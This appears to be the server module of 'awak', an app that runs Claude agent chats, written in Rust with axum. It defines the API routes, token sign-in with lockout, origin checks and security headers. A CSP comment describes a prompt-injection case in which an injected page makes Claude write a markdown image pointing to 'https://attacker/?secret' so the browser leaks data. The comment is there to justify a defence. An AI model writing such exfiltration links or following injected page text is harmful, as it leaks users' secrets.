//! `awak serve`: runs awak without a window and serves the web app (for the
//! iPad, phones and other browsers) with an HTTP API and live updates over
//! a websocket.

use std::io::{Read as _, Write as _};
use std::path::Path as FsPath;
use std::sync::Arc;
use std::time::Duration;

use axum::extract::ws::{Message, WebSocket, WebSocketUpgrade};
use axum::extract::{Path, Query, Request, State};
use axum::http::{HeaderMap, StatusCode, Uri, header};
use axum::middleware::{self, Next};
use axum::response::{IntoResponse, Response};
use axum::routing::{delete, get, post};
use axum::{Json, Router};
use futures::{SinkExt as _, StreamExt as _};
use serde::Deserialize;
use serde_json::{Value, json};
use tokio::sync::broadcast::error::RecvError;

use crate::app::{Kind, Out, Settings, Shared};
use crate::crew::{self, Gender, Handover, Hire, Traits};
use crate::ops::{self, NewWs};
use crate::push::{Push, Sub};
use crate::sched::Schedule;
use crate::{chat, term};

#[derive(rust_embed::Embed)]
#[folder = "$CARGO_MANIFEST_DIR/../../web/dist"]
struct Assets;

#[derive(Clone)]
pub struct Web {
    pub app: Shared,
    pub token: Arc<String>,
    pub push: Arc<Push>,
    /// Recent failed sign-ins, by client address.
    pub failures: Arc<std::sync::Mutex<Failures>>,
}

/// Failed sign-ins allowed from one address in `LOCK_WINDOW` before sign-in
/// is refused to that address until the window has passed. Counted per
/// address, not for everyone: a global count let anyone keep the owner from
/// signing in on a new device. The token is 192 random bits, so this only
/// stops noise; it never locks out a session that is signed in.
const MAX_FAILURES: usize = 10;
const LOCK_WINDOW: Duration = Duration::from_secs(15 * 60);
/// Addresses remembered at most (forged headers on a direct connection could
/// make up new ones); past this, the oldest are dropped.
const MAX_TRACKED: usize = 10_000;

#[derive(Default)]
pub struct Failures(std::collections::HashMap<String, Vec<std::time::Instant>>);

impl Failures {
    fn prune(&mut self) {
        self.0.retain(|_, v| {
            v.retain(|t| t.elapsed() < LOCK_WINDOW);
            !v.is_empty()
        });
    }

    fn locked(&mut self, who: &str) -> bool {
        self.prune();
        self.0.get(who).is_some_and(|v| v.len() >= MAX_FAILURES)
    }

    fn fail(&mut self, who: &str) {
        if self.0.len() >= MAX_TRACKED && !self.0.contains_key(who) {
            self.prune();
            if self.0.len() >= MAX_TRACKED {
                let oldest = self.0.iter().min_by_key(|(_, v)| v.last().copied()).map(|(k, _)| k.clone());
                if let Some(k) = oldest {
                    self.0.remove(&k);
                }
            }
        }
        self.0.entry(who.to_string()).or_default().push(std::time::Instant::now());
    }
}

/// Extra origins the web app may be used from (`AWAK_ORIGINS`, comma
/// separated, e.g. `https://awak.example.com`), for a proxy that does not
/// pass the visitor's Host on. Normally none are needed: the page's own
/// host is always allowed.
fn extra_origins() -> &'static [String] {
    static O: std::sync::OnceLock<Vec<String>> = std::sync::OnceLock::new();
    O.get_or_init(|| {
        std::env::var("AWAK_ORIGINS")
            .unwrap_or_default()
            .split(',')
            .map(|s| s.trim().trim_end_matches('/').to_ascii_lowercase())
            .filter(|s| !s.is_empty())
            .collect()
    })
}

/// Whether a browser request from `origin` may use this server. The cookie
/// is `SameSite=Strict`, but "site" means the registrable domain: every
/// other `*.ployin.dev` site (anyone can publish one) is the same site and
/// its pages get the cookie sent along, on websockets and on plain POSTs
/// alike. So the origin itself must be this server's: its host is the
/// request's Host (or the proxy's X-Forwarded-Host), with https behind an
/// https proxy, or it is listed in `extra`.
pub fn origin_allowed(origin: &str, host: Option<&str>, forwarded_host: Option<&str>, https: bool, extra: &[String]) -> bool {
    let origin = origin.trim().trim_end_matches('/').to_ascii_lowercase();
    if extra.contains(&origin) {
        return true;
    }
    let Some((scheme, authority)) = origin.split_once("://") else { return false };
    if https && scheme != "https" {
        return false;
    }
    if !matches!(scheme, "https" | "http") || authority.is_empty() {
        return false;
    }
    [host, forwarded_host].into_iter().flatten().any(|h| h.trim().eq_ignore_ascii_case(authority))
}

/// Refuses requests a browser sends from a page of another origin (see
/// `origin_allowed`). Requests without an Origin (curl, scripts, a plain
/// navigation) go on; the API still needs the token.
async fn origin_guard(req: Request, next: Next) -> Response {
    let h = req.headers();
    if let Some(origin) = h.get(header::ORIGIN) {
        let host = h.get(header::HOST).and_then(|v| v.to_str().ok()).map(str::to_string).or_else(|| req.uri().authority().map(|a| a.to_string()));
        let fwd = h.get("x-forwarded-host").and_then(|v| v.to_str().ok());
        let ok = origin.to_str().is_ok_and(|o| origin_allowed(o, host.as_deref(), fwd, is_https(h), extra_origins()));
        if !ok {
            tracing::warn!(
                "refused {} {} from origin {:?} (host {:?}); set AWAK_ORIGINS if this is your own address",
                req.method(),
                req.uri().path(),
                origin,
                host.unwrap_or_default()
            );
            return (StatusCode::FORBIDDEN, "requests from other sites are not allowed").into_response();
        }
    }
    next.run(req).await
}

type Res<T> = Result<T, (StatusCode, String)>;

fn bad(e: impl ToString) -> (StatusCode, String) {
    (StatusCode::BAD_REQUEST, e.to_string())
}

fn missing(what: &str) -> (StatusCode, String) {
    (StatusCode::NOT_FOUND, format!("no such {what}"))
}

/// Writes a file only the owner can read.
pub fn write_private(p: &FsPath, bytes: &[u8]) -> std::io::Result<()> {
    use std::os::unix::fs::OpenOptionsExt;
    let tmp = p.with_extension("tmp");
    let mut f = std::fs::OpenOptions::new().create(true).write(true).truncate(true).mode(0o600).open(&tmp)?;
    f.write_all(bytes)?;
    std::fs::rename(tmp, p)
}

/// The web app served from the desktop window (Settings → General → Also
/// serve the web app): the same as `awak serve`, on the window's data, so
/// the phone and the desktop show the same chats. (address, stop)
static WINDOW: std::sync::Mutex<Option<(String, tokio::sync::watch::Sender<bool>)>> = std::sync::Mutex::new(None);
static WINDOW_ERROR: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

/// Starts serving the web app from the window on `bind` (addresses, comma
/// separated), in place of one that runs. Returns where it listens.
pub async fn serve_window(app: Shared, bind: String) -> anyhow::Result<String> {
    stop_window();
    let res = async {
        let mut listeners = vec![];
        for addr in bind.split(',').map(str::trim).filter(|a| !a.is_empty()) {
            listeners.push(tokio::net::TcpListener::bind(addr).await.map_err(|e| anyhow::anyhow!("cannot listen on {addr}: {e}"))?);
        }
        anyhow::ensure!(!listeners.is_empty(), "say which address to listen on, e.g. 127.0.0.1:3200");
        let push = Arc::new(Push::load(&app.data, None)?);
        let token = token(&app.data)?;
        let router = router(Web { app: app.clone(), token: Arc::new(token), push: push.clone(), failures: Default::default() });
        let (tx, rx) = tokio::sync::watch::channel(false);
        for tcp in listeners {
            let (router, mut rx) = (router.clone(), rx.clone());
            tokio::spawn(async move {
                let _ = axum::serve(tcp, router)
                    .with_graceful_shutdown(async move {
                        let _ = rx.changed().await;
                    })
                    .await;
            });
        }
        let notify = tokio::spawn(crate::push::run(app.clone(), push));
        let mut done = rx;
        tokio::spawn(async move {
            let _ = done.changed().await;
            notify.abort();
        });
        tracing::info!("awak {} serving the web app from the window on {bind}", crate::update::CURRENT);
        *WINDOW.lock().unwrap() = Some((bind.clone(), tx));
        anyhow::Ok(bind.clone())
    }
    .await;
    *WINDOW_ERROR.lock().unwrap() = res.as_ref().err().map(|e| e.to_string());
    res
}

/// Stops the web app served from the window, if it runs.
pub fn stop_window() {
    if let Some((_, tx)) = WINDOW.lock().unwrap().take() {
        let _ = tx.send(true);
    }
}

/// Where the window serves the web app, or why it could not.
pub fn window_status() -> (Option<String>, Option<String>) {
    (WINDOW.lock().unwrap().as_ref().map(|(b, _)| b.clone()), WINDOW_ERROR.lock().unwrap().clone())
}

/// The access token for the web app, made on first use.
pub fn token(data: &FsPath) -> anyhow::Result<String> {
    let p = data.join("web-token");
    if let Ok(t) = std::fs::read_to_string(&p)
        && t.trim().len() >= 20 {
            return Ok(t.trim().to_string());
        }
    let mut bytes = [0u8; 24];
    std::fs::File::open("/dev/urandom")?.read_exact(&mut bytes)?;
    use base64::Engine as _;
    let t = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(bytes);
    std::fs::create_dir_all(data)?;
    // Made once, whoever asks first: the server and the Teams extension ask
    // at the same start (and `awak token` may too). A link only lands where
    // there is no file yet, so a second one made meanwhile gives way to it.
    static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
    let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let tmp = data.join(format!(".web-token-{}-{n}", std::process::id()));
    write_private(&tmp, t.as_bytes())?;
    let linked = std::fs::hard_link(&tmp, &p);
    let _ = std::fs::remove_file(&tmp);
    match linked {
        Ok(()) => Ok(t),
        Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
            let t = std::fs::read_to_string(&p)?.trim().to_string();
            anyhow::ensure!(t.len() >= 20, "{} is not a token", p.display());
            Ok(t)
        }
        Err(e) => Err(e.into()),
    }
}

/// Every API read is a POST: the server may sit behind a CDN whose cache
/// rule ignores Cache-Control (ployin.dev's caches any 200 GET), and no CDN
/// caches POST. Signed-in data must never land in a shared cache.
pub fn router(web: Web) -> Router {
    let api = Router::new()
        .route("/api/state", post(state))
        .route("/api/events/{id}", post(events))
        .route("/api/workspaces/{id}/prompts", post(prompts))
        .route("/api/workspaces", post(create))
        .route("/api/ask", post(ask))
        .route("/api/workspaces/{id}", axum::routing::patch(patch).delete(remove))
        .route("/api/workspaces/{id}/send", post(send))
        .route("/api/workspaces/{id}/asking", post(ws_asking))
        .route("/api/workspaces/{id}/permission", post(ws_permission))
        .route("/api/workspaces/{id}/complete", post(complete))
        .route("/api/workspaces/{id}/commands", post(commands))
        .route("/api/uploads", post(upload).layer(axum::extract::DefaultBodyLimit::max(UPLOAD_MAX)))
        .route("/api/uploads/file", post(upload_file))
        .route("/api/workspaces/{id}/perm", post(perm))
        .route("/api/workspaces/{id}/do/{action}", post(action))
        .route("/api/workspaces/{id}/queued", post(queued))
        .route("/api/workspaces/{id}/trust-folder", post(trust_folder))
        .route("/api/workspaces/{id}/mcp", post(mcp_fix))
        .route("/api/schedules", post(sched_save))
        .route("/api/schedules/{id}", delete(sched_delete))
        .route("/api/settings", axum::routing::put(settings))
        .route("/api/workspaces/{id}/watch-now", post(watch_now))
        .route("/api/browser/connections", post(browser_connections))
        .route("/api/backup", post(backup_now))
        .route("/api/browser/reset", post(browser_reset))
        .route("/api/extension/folder", post(extension_folder))
        .route("/api/extension/sync", post(extension_sync))
        .route("/api/dirs", post(dirs))
        .route("/api/crew", post(hire))
        .route("/api/crew/suggest", post(suggest))
        .route("/api/crew/{id}/memory", post(memory))
        .route("/api/crew/{id}/look", post(new_look))
        .route("/api/crew/{id}/complete", post(crew_complete))
        .route("/api/crew/{id}/character/suggest", post(character_suggest))
        .route("/api/crew/{id}/character", post(character_set))
        .route("/api/crew/{id}/folder", post(crew_folder))
        .route("/api/crew/{id}/account", post(crew_account))
        .route("/api/crew/{id}/worktree", post(crew_worktree))
        .route("/api/crew/{id}/budget", post(crew_budget))
        .route("/api/workspaces/{id}/budget", post(ws_budget))
        .route("/api/jobs/{id}/budget", post(job_budget))
        .route("/api/crew/random-name", post(random_name))
        .route("/api/avatar/{id}", get(avatar))
        .route("/api/avatar-preview", get(avatar_preview))
        .route("/api/crew/{id}/jobs", post(job_add))
        .route("/api/reviews", post(review_open))
        .route("/api/reviews/dismiss", post(review_dismiss))
        .route("/api/reviews/again", post(review_again))
        .route("/api/reviews/ok", post(review_ok))
        .route("/api/pr", post(pull_request))
        .route("/api/issue", post(github_issue))
        .route("/api/jira/ticket", post(jira_ticket))
        .route("/api/jenkins/page", post(jenkins_page))
        .route("/api/jenkins/stop", post(jenkins_stop))
        .route("/api/jira/test", post(jira_test))
        .route("/api/reviews/skip", post(review_skip))
        .route("/api/reviews/pause", post(review_pause))
        .route("/api/reviews/local", post(review_local))
        .route("/api/reviews/jenkins", post(review_jenkins))
        .route("/api/jenkins/test", post(jenkins_test))
        .route("/api/reviews/resume", post(review_resume))
        .route("/api/reviews/stop", post(review_stop))
        .route("/api/usage", post(usage))
        .route("/api/update", post(update_status))
        .route("/api/plugins/install", post(plugin_install))
        .route("/api/plugins/reload", post(plugins_reload))
        .route("/api/plugin-git/find", post(plugin_git_find))
        .route("/api/plugin-git/install", post(plugin_git_install))
        .route("/api/plugins/{name}/update", post(plugin_update))
        .route("/api/plugins/{name}/source", post(plugin_source))
        .route("/api/plugins/{name}/page/{page}", post(plugin_page))
        .route("/api/plugins/{name}/action", post(plugin_action))
        .route("/api/plugins/{name}/settings", post(plugin_settings))
        .route("/api/plugins/{name}/restart", post(plugin_restart))
        .route("/api/plugins/{name}/remove", post(plugin_remove))
        .route("/api/plugins/{name}/move", post(plugin_move))
        .route("/api/update/install", post(update_install))
        .route("/api/update/restart", post(update_restart))
        .route("/api/update/whats-new", axum::routing::delete(whats_new_dismiss))
        .route("/api/extension/status", post(extension_status))
        .route("/api/restore", post(restore))
        .route("/api/workspaces/{id}/written", post(written_file))
        .route("/api/playbooks", post(playbooks_list))
        .route("/api/playbooks/text", post(playbook_text))
        .route("/api/playbooks/save", post(playbook_save))
        .route("/api/playbooks/delete", post(playbook_delete))
        .route("/api/playbooks/dialog", post(playbook_dialog))
        .route("/api/playbooks/run", post(playbook_run))
        .route("/api/playbooks/runs/{id}/{what}", post(playbook_run_do))
        .route("/api/playbooks/suggestions/{key}/{what}", post(playbook_suggestion))
        .route("/api/playbooks/drafts/{id}/{what}", post(playbook_draft))
        .route("/api/skills", post(skills_list))
        .route("/api/skills/read", post(skill_read))
        .route("/api/skills/delete", post(skill_delete))
        .route("/api/skills/drafts/{id}/save", post(skill_save))
        .route("/api/skills/drafts/{id}/discard", post(skill_discard))
        .route("/api/workspaces/{id}/make-skill", post(make_skill))
        .route("/api/replies/{id}/send", post(reply_send))
        .route("/api/replies/{id}/discard", post(reply_discard))
        .route("/api/replies/{id}/restore", post(reply_restore))
        .route("/api/replies/{id}/posted", post(reply_posted))
        .route("/api/replies/{id}/job", post(reply_job))
        .route("/api/replies/{id}/targets", post(reply_targets))
        .route("/api/replies/{id}/send-to", post(reply_send_to))
        .route("/api/replies/{id}/answer", post(reply_answer))
        .route("/api/crew/{id}/let-go", post(let_go))
        .route("/api/jobs/{id}/send-back", post(job_send_back))
        .route("/api/jobs/{id}", delete(job_delete))
        .route("/api/jobs/{id}/pin", post(job_pin))
        .route("/api/jobs/{id}/rename", post(job_rename))
        .route("/api/jobs/{id}/move", post(job_move))
        .route("/api/jobs/{id}/worktree/remove", post(job_tree_remove))
        .route("/api/accounts/{id}/status", post(account_status))
        .route("/api/accounts/{id}/login", post(account_login))
        .route("/api/rag/search", post(rag_search))
        .route("/api/rag/status", post(rag_status))
        .route("/api/push", post(push_sub).delete(push_unsub))
        .route("/api/push/test", post(push_test))
        .route("/ws", get(bus))
        .route("/ws/term/{id}", get(ws_term))
        .layer(middleware::from_fn_with_state(web.clone(), auth));
    Router::new()
        .route("/api/login", post(login))
        .route("/api/logout", post(logout))
        // The Android app (android/): public, nothing secret in either.
        .route("/.well-known/assetlinks.json", get(asset_links))
        .route("/download/awak.apk", get(android_apk))
        .merge(api)
        .fallback(assets)
        .layer(middleware::from_fn(origin_guard))
        .layer(middleware::from_fn(security_headers))
        .with_state(web)
}

/// The Android app's files, in `<data>/android/` (android/build.sh makes
/// them): which app may open this site full screen (its key's
/// fingerprint), and the app itself.
async fn asset_links(State(web): State<Web>) -> Response {
    match tokio::fs::read(web.app.data.join("android/assetlinks.json")).await {
        Ok(b) => ([(header::CONTENT_TYPE, "application/json")], b).into_response(),
        Err(_) => StatusCode::NOT_FOUND.into_response(),
    }
}

async fn android_apk(State(web): State<Web>) -> Response {
    match tokio::fs::read(web.app.data.join("android/awak.apk")).await {
        Ok(b) => (
            [(header::CONTENT_TYPE, "application/vnd.android.package-archive"), (header::CONTENT_DISPOSITION, "attachment; filename=\"awak.apk\"")],
            b,
        )
            .into_response(),
        Err(_) => (StatusCode::NOT_FOUND, "No Android app on this server yet (android/build.sh, then copy it to <data>/android/awak.apk).").into_response(),
    }
}

/// The Content-Security-Policy: scripts, data and pictures only from awak
/// itself. Pictures from elsewhere matter most: a chat shows what Claude
/// writes, and Claude may have read a page that told it to write
/// `![](https://attacker/?secret)`; the browser would fetch that by itself.
/// Styles may be inline (Svelte's `style=` and xterm.js need it). `host`
/// adds this server's websocket address for browsers whose 'self' does not
/// cover ws:/wss: (older Safari).
pub fn csp(host: Option<&str>) -> String {
    let host = host.filter(|h| !h.is_empty() && h.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':' | '[' | ']')));
    // ws: only for plain-http use on a LAN (an https page cannot use it).
    let ws = host.map(|h| format!(" wss://{h} ws://{h}")).unwrap_or_default(); // nosemgrep: javascript.lang.security.detect-insecure-websocket.detect-insecure-websocket
    format!(
        "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; \
         font-src 'self' data:; connect-src 'self'{ws}; worker-src 'self'; manifest-src 'self'; object-src 'none'; \
         base-uri 'none'; form-action 'self'; frame-ancestors 'none'"
    )
}

/// awak can be reached from the internet (behind a proxy), so: no framing by
/// other sites, no MIME sniffing, no referrer, a strict CSP, HTTPS only once
/// seen over HTTPS, and API answers never cached.
async fn security_headers(req: Request, next: Next) -> Response {
    let api = req.uri().path().starts_with("/api/");
    let https = is_https(req.headers());
    let host = req.headers().get(header::HOST).and_then(|v| v.to_str().ok()).map(str::to_string);
    let mut res = next.run(req).await;
    let h = res.headers_mut();
    h.insert(header::X_FRAME_OPTIONS, header::HeaderValue::from_static("DENY"));
    h.insert(header::X_CONTENT_TYPE_OPTIONS, header::HeaderValue::from_static("nosniff"));
    h.insert(header::REFERRER_POLICY, header::HeaderValue::from_static("no-referrer"));
    if let Ok(v) = header::HeaderValue::from_str(&csp(host.as_deref())) {
        h.insert(header::CONTENT_SECURITY_POLICY, v);
    }
    if https {
        h.insert(header::STRICT_TRANSPORT_SECURITY, header::HeaderValue::from_static("max-age=31536000"));
    }
    if api {
        h.insert(header::CACHE_CONTROL, header::HeaderValue::from_static("no-store, private"));
    }
    res
}

pub(crate) fn same(a: &str, b: &str) -> bool {
    a.len() == b.len() && a.bytes().zip(b.bytes()).fold(0u8, |acc, (x, y)| acc | (x ^ y)) == 0
}

fn cookie_token(headers: &HeaderMap) -> Option<String> {
    headers
        .get_all(header::COOKIE)
        .iter()
        .filter_map(|v| v.to_str().ok())
        .flat_map(|v| v.split(';'))
        .find_map(|kv| kv.trim().strip_prefix("awak=").map(str::to_string))
}

async fn auth(State(web): State<Web>, headers: HeaderMap, req: Request, next: Next) -> Response {
    let bearer = headers
        .get(header::AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.strip_prefix("Bearer "))
        .map(str::to_string);
    let given = bearer.or_else(|| cookie_token(&headers)).unwrap_or_default();
    if same(&given, &web.token) {
        next.run(req).await
    } else {
        (StatusCode::UNAUTHORIZED, "sign in first").into_response()
    }
}

#[derive(Deserialize)]
struct LoginBody {
    token: String,
}

fn cookie(value: &str, max_age: u64, secure: bool) -> String {
    let secure = if secure { "; Secure" } else { "" };
    format!("awak={value}; Path=/; HttpOnly; SameSite=Strict; Max-Age={max_age}{secure}")
}

fn is_https(headers: &HeaderMap) -> bool {
    headers.get("x-forwarded-proto").and_then(|v| v.to_str().ok()) == Some("https")
}

async fn login(State(web): State<Web>, headers: HeaderMap, Json(b): Json<LoginBody>) -> Response {
    let who = client_ip(&headers);
    if web.failures.lock().unwrap().locked(&who) {
        return (StatusCode::TOO_MANY_REQUESTS, "Too many wrong tokens. Sign-in is paused for 15 minutes.").into_response();
    }
    if !same(b.token.trim(), &web.token) {
        web.failures.lock().unwrap().fail(&who);
        tracing::warn!("failed sign-in from {who}");
        // Slows down guessing.
        tokio::time::sleep(Duration::from_millis(800)).await;
        return (StatusCode::UNAUTHORIZED, "That token was not accepted.").into_response();
    }
    let c = cookie(&web.token, 400 * 24 * 3600, is_https(&headers));
    (StatusCode::NO_CONTENT, [(header::SET_COOKIE, c)]).into_response()
}

fn client_ip(headers: &HeaderMap) -> String {
    ["cf-connecting-ip", "x-forwarded-for"]
        .iter()
        .find_map(|k| headers.get(*k).and_then(|v| v.to_str().ok()))
        .and_then(|v| v.split(',').next())
        .map(str::trim)
        .filter(|v| !v.is_empty())
        .unwrap_or("a direct connection")
        .to_string()
}

async fn logout(headers: HeaderMap) -> Response {
    (StatusCode::NO_CONTENT, [(header::SET_COOKIE, cookie("", 0, is_https(&headers)))]).into_response()
}

async fn assets(uri: Uri) -> Response {
    let path = uri.path().trim_start_matches('/');
    let path = if path.is_empty() { "index.html" } else { path };
    let (file, path) = match Assets::get(path) {
        Some(f) => (f, path),
        // Paths without a file are app routes.
        None if !path.starts_with("api/") && !path.contains('.') => match Assets::get("index.html") {
            Some(f) => (f, "index.html"),
            None => return (StatusCode::NOT_FOUND, "the web app was not built into this binary").into_response(),
        },
        None => return StatusCode::NOT_FOUND.into_response(),
    };
    let mime = mime_guess::from_path(path).first_or_octet_stream();
    let cache = if path.starts_with("assets/") { "public, max-age=31536000, immutable" } else { "no-cache" };
    ([(header::CONTENT_TYPE, mime.as_ref().to_string()), (header::CACHE_CONTROL, cache.to_string())], file.data)
        .into_response()
}

async fn state(State(web): State<Web>) -> Json<Value> {
    let app = &web.app;
    let scheds = app.schedules.lock().unwrap().clone();
    let crews = app.crews.lock().unwrap().clone();
    let jobs = app.jobs.lock().unwrap().clone();
    let usage = app.usage.lock().unwrap().clone();
    let presets: Vec<Value> =
        crew::PRESETS.iter().map(|p| json!({"name": p.name, "blurb": p.blurb, "traits": p.traits})).collect();
    let traits: Vec<Value> =
        crew::TRAIT_LABELS.iter().map(|(n, lo, hi)| json!({"name": n, "low": lo, "high": hi})).collect();
    let modes: Vec<Value> = ops::MODES.iter().map(|(m, l)| json!({"id": m, "label": l})).collect();
    let genders: Vec<Value> =
        Gender::ALL.iter().map(|g| json!({"id": g, "label": g.label(), "pronouns": g.pronouns()})).collect();
    Json(json!({
        "workspaces": app.list(), "reviews": crate::review::load(app), "replies": crate::replies::load(app), "posts": crate::posts::load(app), "watches": crate::pagewatch::load(app), "skill_drafts": crate::skills::drafts(app), "playbook_drafts": crate::learn::drafts(app), "repeats": crate::learn::suggestions(app).iter().map(crate::learn::to_json).collect::<Vec<_>>(), "plugins": crate::plugins::views(app), "plugins_dir": crate::plugins::dir(&app.data), "slack_connector": app.slack_connector(), "schedules": scheds, "crews": crews, "jobs": jobs, "usage": usage,
        "settings": app.settings(), "defaults": Settings::default(), "jira": jira_status(), "jenkins": crate::jenkins::env_status(), "home": std::env::var("HOME").unwrap_or_default(),
        "agy_memory": crate::agy_store::supported(), "agy_has": crate::models::agy(app), "claude_models": crate::models::CLAUDE,
        "host": hostname(), "version": crate::update::CURRENT, "terminal": true,
        "presets": presets, "traits": traits, "modes": modes, "genders": genders,
        "push_key": web.push.public, "push_subs": web.push.count(),
        "accounts": app.accounts(), "usages": app.usages.lock().unwrap().clone(),
        "forecasts": crate::budget::forecasts(app),
    }))
}

/// Which JIRA_* variables were found (no secret), read once off the
/// request's thread: null until then.
fn jira_status() -> Value {
    match crate::jira::env_cached() {
        Some((_, st)) => serde_json::to_value(st).unwrap_or_default(),
        None => {
            tokio::task::spawn_blocking(crate::jira::env);
            Value::Null
        }
    }
}

fn hostname() -> String {
    std::fs::read_to_string("/etc/hostname")
        .map(|s| s.trim().to_string())
        .ok()
        .filter(|s| !s.is_empty())
        .or_else(|| {
            let out = std::process::Command::new("hostname").output().ok()?;
            Some(String::from_utf8_lossy(&out.stdout).trim().to_string())
        })
        .unwrap_or_default()
}

#[derive(Deserialize)]
struct Limit {
    limit: Option<usize>,
    /// From this event (and a few before it) to the end, instead: to show a
    /// chat back to an older prompt.
    from_seq: Option<u64>,
}

async fn events(State(web): State<Web>, Path(id): Path<String>, Query(q): Query<Limit>) -> Res<Json<Vec<Value>>> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    Ok(Json(match q.from_seq {
        Some(seq) => web.app.events_from(&w.id, seq, 20),
        None => web.app.events(&w.id, q.limit.unwrap_or(800).min(5000)),
    }))
}

/// Your prompts in a chat, oldest first (kept apart from its log).
async fn prompts(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    Ok(Json(Value::Array(web.app.prompts(&w.id).into_iter().map(|(text, seq)| json!({"text": text, "seq": seq})).collect())))
}

async fn create(State(web): State<Web>, Json(b): Json<NewWs>) -> Res<Json<Value>> {
    let w = ops::create(&web.app, NewWs { oneshot: false, from: None, ..b }).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(w).unwrap_or_default()))
}

/// Starts a quick prompt; the reply arrives over the websocket.
async fn ask(State(web): State<Web>, Json(b): Json<NewWs>) -> Res<Json<Value>> {
    let b = NewWs { oneshot: true, kind: Some(Kind::Chat), from: None, ..b };
    let w = ops::create(&web.app, b).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(w).unwrap_or_default()))
}

#[derive(Deserialize)]
struct Patch {
    name: Option<String>,
    model: Option<String>,
    /// Its own effort; "": the setting.
    effort: Option<String>,
    permission_mode: Option<String>,
    /// Another account: an id, "default" or "auto" (of the chat's agent).
    /// One of another agent switches the chat to it (ops::set_account).
    account: Option<String>,
    /// Forget an "Always allow … here" rule.
    remove_rule: Option<String>,
}

async fn patch(State(web): State<Web>, Path(id): Path<String>, Json(p): Json<Patch>) -> Res<StatusCode> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    if let Some(n) = p.name {
        ops::rename(&web.app, &w.id, &n);
    }
    if let Some(m) = p.model {
        ops::set_model(&web.app, &w.id, &m);
    }
    if let Some(e) = p.effort {
        ops::set_effort(&web.app, &w.id, &e).map_err(bad)?;
    }
    if let Some(a) = p.account {
        // Carrying a conversation to another agent reads and writes files
        // (and may ask Codex): not on the server's own threads.
        let (app, id) = (web.app.clone(), w.id.clone());
        tokio::task::spawn_blocking(move || ops::set_account(&app, &id, &a)).await.map_err(bad)?.map_err(bad)?;
    }
    if let Some(r) = p.remove_rule {
        ops::remove_rule(&web.app, &w.id, &r);
    }
    if let Some(m) = p.permission_mode {
        if !ops::MODES.iter().any(|(x, _)| *x == m) {
            return Err(bad(format!("unknown permission mode {m}")));
        }
        ops::set_mode(&web.app, &w.id, &m);
    }
    Ok(StatusCode::NO_CONTENT)
}

async fn remove(State(web): State<Web>, Path(id): Path<String>) -> Res<StatusCode> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    if w.crew.is_some() && w.job.is_none() {
        return Err(bad("this is a crew member's chat; let them go from their page instead"));
    }
    ops::delete(&web.app, &w.id);
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
struct SendBody {
    text: String,
}

async fn send(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<SendBody>) -> Res<StatusCode> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    ops::send(&web.app, &w.id, &b.text, None, false, None).await.map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
struct QueuedBody {
    /// edit (take it back into the message box) or send-now.
    action: String,
    /// Which queued message; edit without one takes the last.
    uuid: Option<String>,
}

/// A message waiting for Claude's current turn: back to be edited (its text
/// is the answer), or sent now.
#[derive(Deserialize)]
struct McpBody {
    connect: bool,
}

/// An MCP server the chat could not use: open Claude to connect it (a
/// terminal workspace, returned), or not now.
async fn mcp_fix(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<McpBody>) -> Res<Json<Value>> {
    if b.connect {
        let w = ops::connect_mcp(&web.app, &id).await.map_err(bad)?;
        return Ok(Json(serde_json::to_value(w).unwrap_or_default()));
    }
    web.app.update(&id, |w| {
            let gone: Vec<String> = w.mcp_issues.drain(..).map(|(n, _)| n).collect();
            w.mcp_dismissed.extend(gone);
        });
    Ok(Json(Value::Null))
}

#[derive(Deserialize)]
struct TrustBody {
    accept: bool,
}

/// The chat's folder trust (Claude's dialog, asked by awak): yes or not now.
async fn trust_folder(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<TrustBody>) -> Res<Json<Value>> {
    if b.accept {
        crate::trust::accept(&web.app, &id).map_err(bad)?;
    } else {
        crate::trust::dismiss(&web.app, &id);
    }
    Ok(Json(Value::Null))
}

async fn queued(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<QueuedBody>) -> Res<Json<Value>> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    let gone = || (StatusCode::CONFLICT, "Claude already has it; it reads it next.".to_string());
    match b.action.as_str() {
        "edit" => Ok(Json(json!({"text": crate::chat::unqueue(&web.app, &w.id, b.uuid.as_deref()).ok_or_else(gone)?}))),
        "send-now" => {
            let u = b.uuid.ok_or_else(|| bad("which message"))?;
            if !crate::chat::send_now(&web.app, &w.id, &u) {
                return Err(gone());
            }
            Ok(Json(json!({})))
        }
        a => Err(bad(format!("unknown action {a}"))),
    }
}

#[derive(Deserialize)]
struct CompleteBody {
    token: String,
}

/// Suggestions for the `/command` or `@path` being typed (complete.rs).
async fn complete(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<CompleteBody>) -> Res<Json<Value>> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    let app = web.app.clone();
    let items = tokio::task::spawn_blocking(move || crate::complete::suggest(&app, &w.cwd, &b.token)).await.map_err(bad)?;
    Ok(Json(json!({ "items": items })))
}

/// The commands and skills known for a chat's folder (for highlighting).
async fn commands(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let w = web.app.get(&id).ok_or_else(|| missing("workspace"))?;
    Ok(Json(json!({ "items": crate::complete::known(&web.app, &w.cwd) })))
}

/// Suggestions for the new-job form: like a chat's, from the crew member's folder.
